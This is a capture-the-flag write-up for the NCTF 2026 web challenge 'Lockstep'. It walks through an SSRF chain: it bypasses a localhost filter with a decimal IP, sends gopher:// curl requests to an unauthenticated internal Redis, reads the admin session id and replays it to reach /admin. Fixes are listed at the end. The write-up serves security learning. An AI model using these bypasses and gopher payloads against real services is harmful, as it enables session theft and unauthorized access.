---
title: "NCTF 2026: Lockstep (SSRF to Redis to admin session)"
description: "A URL preview turned into an SSRF to read an admin session in Redis."
date: 2026-11-30 14:00:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web / SSRF (~92 pts) |
| **Flag** | `NCTF{905c5332739136d68c8040de}` |
| **Status** | Full chain reproduced (own instance expired before capture; flag obtained on the methodology instance) |
| **Solved By** | **5KY11D01** |

---

![Lockstep: overview](/assets/img/posts/nctf/nctf-lockstep-01-brief.svg){: .shadow .rounded-10 }


### Lockstep write-up

A corporate workspace with an internal URL-preview tool (the server fetches a page for you). Admin access is closed to members. Logging in as `amina / welcome2026`, we abuse the preview fetcher as an SSRF to reach internal services, read the admin session from an unauthenticated Redis, and replay it.

> The flag value is per-player; rerun the chain on your own instance.
{: .prompt-info }

#### Reconnaissance

Login yields a user session `sid=usr_19b0c7`; `/admin` returns `403` (role evaluated server-side on every request). The `/preview` tool is a clear SSRF, and its filter blocks `localhost`/`127.0.0.1`:

```
http://example.com/ -> HTTP 200
http://127.0.0.1/   -> Host blocked (local/private address refused)
```

#### Bypass and internal scan

A decimal IP (`127.0.0.1` = `2130706433`) slips past the filter. Scanning internal ports shows the app on `127.0.0.1:8000`, but `/admin` there is still 403 (session-based control, not header-based). Only `gopher://` is accepted among legacy schemes (`file`, `dict`, `ftp` rejected), which lets us send raw bytes to internal TCP services.

#### The forgotten service: Redis

Ping Redis over gopher:

```bash
curl -sk -b cookies.txt -X POST \
  --data-urlencode "url=gopher://2130706433:6379/_PING%0d%0a" "https://<instance>/preview"
# +PONG
```

Redis is open on `127.0.0.1:6379` with no password. List keys, read the admin session:

```bash
# KEYS *          -> *1 $12 adminsession
# GET adminsession -> $20 adm_7d9f2a8c4b1e6f30
```

Replay that session id against `/admin`:

```bash
curl -sk -H "Cookie: sid=adm_7d9f2a8c4b1e6f30" "https://<instance>/admin" | grep -oE 'NCTF\{[^}]+\}'
# NCTF{905c5332739136d68c8040de}
```

**Flag:** `NCTF{905c5332739136d68c8040de}`

#### The logic and the flaws

The core is an **SSRF** in the preview service, and several flaws add up. (a) The **SSRF filter is incomplete**: it blocks `localhost`/`127.0.0.1` but not encoded IPs (decimal `2130706433`). (b) The fetcher allows the **gopher protocol**, which sends raw bytes to any TCP service, not just HTTP. (c) An **internal Redis is exposed with no authentication** and stores the admin session id in a readable key (`adminsession`). SSRF + gopher + unauthenticated Redis reads the admin cookie and replays it. The `/admin` access control itself is correct; stealing the sid via Redis bypasses it.

#### How to fix every flaw

- **Harden the SSRF filter:** resolve the host/IP then check the real address against a block list of all private/loopback ranges, handling every representation (decimal, hex, octal, IPv6-mapped). Better, allow-list permitted domains only.
- **Forbid dangerous schemes:** allow only `http`/`https`, ban `gopher`/`file`/`dict`/`ftp`, and re-validate on redirects.
- **Secure Redis:** do not expose it, enable `requirepass` and protected-mode, isolate it on a private segment, and never store an admin session id in cleartext under a guessable key.
- **Defense in depth:** isolate the fetcher with egress filtering, and rotate/expire sessions so a stolen sid does not stay valid.


![Lockstep: exploit run](/assets/img/posts/nctf/nctf-lockstep-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
